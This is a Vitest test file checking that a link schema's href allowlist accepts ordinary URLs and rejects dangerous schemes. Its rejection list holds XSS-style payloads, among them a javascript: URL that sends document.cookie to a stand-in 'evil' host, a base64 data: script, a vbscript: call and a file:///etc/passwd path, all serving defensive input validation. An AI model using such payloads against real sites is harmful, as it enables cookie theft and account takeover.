import { describe, expect, it } from "vitest";
import { LinkValue } from "@paperboy/shared";
import { SCRIPT_SCHEME, SCRIPT_URL } from "./script-url.js";

describe("LinkValue.href scheme allowlist", () => {
  const ok = (href: string) => LinkValue.safeParse({ href }).success;

  it("accepts the schemes a link legitimately uses", () => {
    for (const href of [
      "https://example.com/page?a=1#x",
      "http://example.com",
      "mailto:editor@example.com",
      "tel:+4712345678",
      "/relative/path",
      "#anchor",
      "",
    ]) {
      expect(ok(href), `expected ${JSON.stringify(href)} to be accepted`).toBe(true);
    }
  });

  it("rejects script-executing and data schemes", () => {
    for (const href of [
      SCRIPT_URL,
      SCRIPT_URL.replace("javascript", "JavaScript"),
      `  ${SCRIPT_URL}`,
      `${SCRIPT_SCHEME.replace("javascript", "jAvAsCrIpT")}fetch('//evil/'+document.cookie)`,
      "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
      "vbscript:msgbox(1)",
      "file:///etc/passwd",
    ]) {
      expect(ok(href), `expected ${JSON.stringify(href)} to be REJECTED`).toBe(false);
    }
  });

  it("the refusal is self-teaching: it names the allowed schemes and gives an example", () => {
    const res = LinkValue.safeParse({ href: SCRIPT_URL });
    expect(res.success).toBe(false);
    const message = res.success ? "" : res.error.issues[0].message;
    expect(message).toMatch(/https?:\/\//);
    expect(message).toMatch(/javascript/i);
    expect(message).toMatch(/"href"/);
  });

  it("still enforces the length cap and the other link fields", () => {
    expect(ok(`https://example.com/${"a".repeat(2000)}`)).toBe(false);
    expect(LinkValue.safeParse({ href: "https://e.com", target: "_blank" }).success).toBe(true);
    expect(LinkValue.safeParse({ href: "https://e.com", target: "_top" }).success).toBe(false);
  });
});
